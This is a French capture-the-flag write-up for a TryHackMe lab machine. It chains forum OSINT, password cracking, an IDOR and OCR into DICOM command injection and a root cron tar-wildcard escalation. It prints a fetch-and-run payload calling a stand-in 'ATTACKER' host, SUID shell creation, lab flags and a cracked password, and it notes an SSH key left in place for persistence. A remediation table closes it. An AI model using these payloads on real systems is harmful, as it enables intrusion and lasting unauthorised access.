# Cypher Creek Clinic — What's the Diagnosis? (Advent of Cyber 2026)

**Plateforme :** TryHackMe — Advent of Cyber 2026
**IP :** `10.130.135.202` · **OS :** Linux (Ubuntu 24.04, `tryhackme-2404`)
**Type :** réseau / DICOM-PACS → web OSINT → RCE → privesc Linux

> Archive **perso** (dépôt privé). Valeurs complètes — flags, AE Title, mot de passe.

| Flag | Valeur |
|------|--------|
| AE Title | `CCPACS7QK2XM4RT9` |
| user.txt | `THM{th1s_institut1on_run5_sh3lls}` |
| root.txt | `THM{d4shing_thr0ugh_th3_sh3ll}` |

---

## 0. Surface

`nmap -Pn -p-` sur `10.130.135.202` :

| Port | Service | Détail |
|------|---------|--------|
| 22/tcp | OpenSSH 9.6p1 | **publickey only** (auth mot de passe désactivée) |
| 8080/tcp | Gunicorn / Flask | portail municipal « The CypherCreek Cyberspace » |
| 11112/tcp | DICOM (DCMTK, `OFFIS_DCMTK_367`) | *Called AET check enabled* |

Le cœur de la room est le **serveur PACS DICOM** sur 11112. Toute association renvoie
`diagnostic = 7` — *Called AE Title Not Recognized* : le serveur exige le bon
**Called AE Title** avant toute opération.

```python
# oracle pynetdicom : le code de rejet dit POURQUOI l'association échoue
from pynetdicom import AE
ae = AE(ae_title=b'FINDSCU')
assoc = ae.associate('10.130.135.202', 11112, ae_title=b'GUESS')
print(assoc.acceptor.primitive.diagnostic)  # 7 = Called AET inconnu, 3 = Calling AET inconnu
```

## 1. L'AE Title ne se brute pas — il se trouve (OSINT)

Erreur classique : brute-forcer le Called AET (noms de vendeurs PACS, vocabulaire
médical, thème « Bandit Yeti », handles OSINT, rockyou, `passdb` nmap…).
**Tout échoue.** L'AET `CCPACS7QK2XM4RT9` est une chaîne **aléatoire** (`[A-Z0-9]{16}`) :
par construction elle n'est pas devinable. Un *AE Title* se comporte ici comme un mot
de passe — si c'est du random, on arrête de bruter et on **cherche la fuite**.

Le chemin passe par le portail web (8080), la ville de Cypher Creek :

1. **Forum *Town Cryer*.** Thread « Password managers – worth it? » : `F1r3wall_Phil`
   explique exactement l'attaque — passer les posts publics d'un membre dans une
   wordlist, « un mot qu'ils aiment + une année ». `RidgeRunner_84` répond qu'il
   **réutilise le même mot de passe partout**, et dans le thread « Cobble's Bakery »
   laisse traîner `#cherrypie` (le nom de son chien/dessert).

2. **Crack du mot de passe réutilisé.**
   ```bash
   cewl -d 3 -m 4 http://10.130.135.202:8080/<profil-RidgeRunner_84> -w words.txt
   # mutation : cherrypie + chaque année 1970..2026 + casses/leet
   ```
   → `RidgeRunner_84 : Cherrypie1991`, valide **à la fois** sur Town Cryer et sur le
   réseau social interne **PeakBook** (réutilisation confirmée).

3. **Messagerie privée PeakBook.** Connecté sous l'identité « Ben Dit » (= *Bandit*,
   le Yeti), sa boîte de réception privée (`/peakbook/messages/11`) contient un
   chantage visant `Dr Will Wellby` (médecin de la clinique), avec une **pièce jointe :
   une photo de la console radiologique**.
   ```bash
   # pièce jointe servie par id séquentiel → IDOR trivial
   curl -s http://10.130.135.202:8080/peakbook/attachment/13 -o console.jpg
   tesseract console.jpg - --psm 6        # OCR
   ```
   L'OCR révèle la config de la station :
   **Called AE Title : `CCPACS7QK2XM4RT9`** · *Calling/Local AE* : `HAYWRD_XR1` ·
   County PACS (Orthanc) `10.81.79.225`.

4. **Confirmation C-ECHO.**
   ```bash
   echoscu -aet HAYWRD_XR1 -aec CCPACS7QK2XM4RT9 10.130.135.202 11112   # Association accepted
   ```

> **Leçon n°1 :** un *Called AE Title* aléatoire ne se brute pas. L'info de config
> technique d'un équipement médical fuite souvent par un canal humain (ici une photo
> dans une messagerie privée). OSINT > dictionnaire.

## 2. Foothold : C-STORE → injection de commande via un tag DICOM

Le SCP est **store-only** : C-FIND / C-MOVE / C-GET → A-ABORT (contrôle d'accès),
mais le **C-STORE est accepté**. Et le backend (Orthanc) **traite** les études reçues :
il interpole le tag **`InstitutionName` (0008,0080)** dans un shell **sans assainir**.

Méthode — test **OOB aveugle** : une étude forgée par tag, chacune avec un payload
qui tape un callback distinct. Seul `InstitutionName` déclenche la requête sortante
(les variantes `$()`, backtick, `;`, `|` fonctionnent toutes).

```python
# forge d'une étude SecondaryCapture avec payload dans InstitutionName
from pydicom.dataset import Dataset, FileMetaDataset
ds = Dataset()
ds.InstitutionName = "$(curl -s http://ATTACKER:8000/<tag>)"   # OOB probe
# ... SOPClassUID = SecondaryCaptureImageStorage, pixel data minimal ...
```

```bash
# injection confirmée → weaponisation : dépôt d'une clé SSH dans ~orthanc/.ssh
#   InstitutionName = $(curl -s http://ATTACKER:8000/s|bash)   # s = stager clé SSH
storescu -aet HAYWRD_XR1 -aec CCPACS7QK2XM4RT9 10.130.135.202 11112 pwn.dcm
ssh -i id_dicom orthanc@10.130.135.202          # uid=116(orthanc), home /var/lib/orthanc
cat /var/lib/orthanc/user.txt                   # THM{th1s_institut1on_run5_sh3lls}
```

> **Leçon n°2 :** sur un PACS, la surface la plus percutante n'est pas l'association,
> c'est le **pipeline de traitement** des études. Un backend qui passe un tag
> (`InstitutionName`, `PatientName`…) à un shell transforme un simple C-STORE en RCE
> non authentifiée. Tester **tous** les tags en OOB aveugle.

## 3. Privesc : wildcard injection `tar` dans un cron root

```bash
cat /etc/cron.d/orthanc-backup
# */5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh
#   -> cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```

Le dossier `archive/` appartient à `orthanc` (notre compte) et le script archive `*`
sans `--` ni chemin protégé. Le glob permet d'injecter des **options** `tar`
(GTFOBins `--checkpoint` / `--checkpoint-action=exec`) :

```bash
cd /var/lib/orthanc/archive
echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' > shell.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
# au prochain passage du cron (≤ 5 min) :
/tmp/rootbash -p -c 'id; cat /root/root.txt'    # euid=0 → THM{d4shing_thr0ugh_th3_sh3ll}
```

## 4. Nettoyage

Supprimé : SUID `rootbash`, fichiers `--checkpoint*` / `shell.sh`, artefacts `/tmp`.
Clé SSH `orthanc` laissée en place pour conserver l'accès (foothold).

## Chaîne complète

```
OSINT forum (RidgeRunner_84 réutilise son mdp)
  → crack CeWL + année = Cherrypie1991  → messagerie privée PeakBook (Ben Dit)
  → IDOR pièce jointe → OCR photo console = AE Title CCPACS7QK2XM4RT9
  → DICOM C-STORE : injection de commande via InstitutionName → shell orthanc (user.txt)
  → tar wildcard --checkpoint dans un cron root → root.txt
```

## Remédiation (côté clinique)

| Faiblesse | Correctif |
|-----------|-----------|
| Config DICOM fuitée par photo dans une messagerie | Ne pas diffuser la config technique par des canaux non maîtrisés |
| Mot de passe réutilisé & dérivable des posts | Gestionnaire de mdp, mdp uniques, MFA, sensibilisation |
| C-STORE : tag DICOM passé à un shell | Ne jamais interpoler un tag dans une commande ; exécuter sans shell, whitelister |
| Store sans contrôle d'accès AET strict | Restreindre les calling AET, journaliser, segmenter le réseau PACS |
| Cron root `tar *` | Chemins absolus, `tar -- ./`, dossier non inscriptible par le service |

## Outils

`nmap`, `pynetdicom`/`pydicom`, `dcmtk` (echoscu/storescu/findscu/movescu), `cewl`,
`tesseract`, `python-requests`, `ffuf`, `ssh-keygen`.
